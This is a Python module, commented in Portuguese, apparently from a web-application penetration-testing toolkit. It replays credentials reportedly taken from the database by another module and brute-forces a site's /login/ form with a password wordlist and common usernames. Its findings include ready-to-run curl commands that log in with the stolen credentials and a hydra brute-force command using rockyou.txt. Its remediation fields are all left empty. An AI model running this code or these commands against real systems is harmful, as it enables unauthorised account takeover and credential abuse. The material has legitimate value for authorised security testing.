"""M17 — credenciais de aplicação: verificação e brute force."""

import os
import time
import re
HASH = re.compile(r"^(pbkdf2_|argon2|\$2[aby]\$|\$argon2|\$pbkdf2|\*[0-9A-F]{40})")

from lib import common, config

META = {"id": "M17"}
BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
USERS = ["admin", "administrador", "teste", "nexus", "root", "player", "gestor"]


def _login(ctx, user, pw):
    r = common.post_form(ctx, "/login/", {"nickname": user, "password": pw}, follow=False)
    return any(c.startswith("sessionid") for c in r.get("set_cookie", [])), r


def run(ctx):
    out, f = [], []
    t0 = time.perf_counter()

    creds = ctx.state.get("creds")
    if creds and HASH.match(str(creds[1])):
        ok, _ = _login(ctx, *creds)
        out.append(f"credencial da BD {creds[0]}:{creds[1]} -> {'ACEITE' if ok else 'recusada'}")
        if ok:
            f.append(common.achado(
                "crit", f"Login válido confirmado: {creds[0]} / {creds[1]}",
                "obtida em M19 e aceite em POST /login/ (sessionid devolvido)",
                "Conta real autenticada: dados privados, acções autenticadas e, "
                "se for admin, gestão total.",
                explorar=[f"curl -c j -s {ctx.base_url}/login/ >/dev/null",
                          f"curl -b j -X POST {ctx.base_url}/login/ "
                          f"-d 'csrfmiddlewaretoken=TOKEN&nickname={creds[0]}&password={creds[1]}'"],
                corrigir=""))
            return common.resultado("\n".join(out), f)
        creds = None

    with open(os.path.join(BASE, "wordlists", "passwords.txt"), encoding="utf-8") as fh:
        pwds = [l.strip() for l in fh if l.strip()][:config.BRUTE_LIMIT]

    tent, achado = 0, None
    for user in USERS:
        for pw in pwds:
            ok, _ = _login(ctx, user, pw)
            tent += 1
            if ok:
                achado = (user, pw)
                break
            if tent >= config.BRUTE_LIMIT:
                break
        if achado or tent >= config.BRUTE_LIMIT:
            break

    dur = round(time.perf_counter() - t0, 2)
    out.append(f"{tent} tentativas em {dur}s ({round(tent / max(dur, .01), 1)} req/s)")

    if achado:
        ctx.state["creds"] = achado
        f.append(common.achado(
            "crit", f"Credenciais válidas: {achado[0]} / {achado[1]}",
            f"sessionid obtido após {tent} tentativa(s)",
            "Entrada na aplicação como utilizador real.",
            explorar=[f"curl -c j -s {ctx.base_url}/login/ >/dev/null"],
            corrigir=""))
        f.append(common.achado(
            "alto", "Login sem rate limiting nem lockout",
            f"{tent} tentativas sem throttling",
            "Dicionário completo é viável contra qualquer conta.",
            explorar=["hydra -l admin -P rockyou.txt " + ctx.host +
                      " http-post-form '/login/:nickname=^USER^&password=^PASS^:F=Credenciais'"],
            corrigir=""))
    else:
        f.append(common.achado(
            "alto", "Nenhuma credencial fraca na lista", f"{tent} tentativas sem sucesso",
            "Passwords fora do dicionário comum; falta a via pela BD (M19).",
            explorar=["correr M19 primeiro e reutilizar as passwords obtidas"], corrigir=""))
    return common.resultado("\n".join(out), f)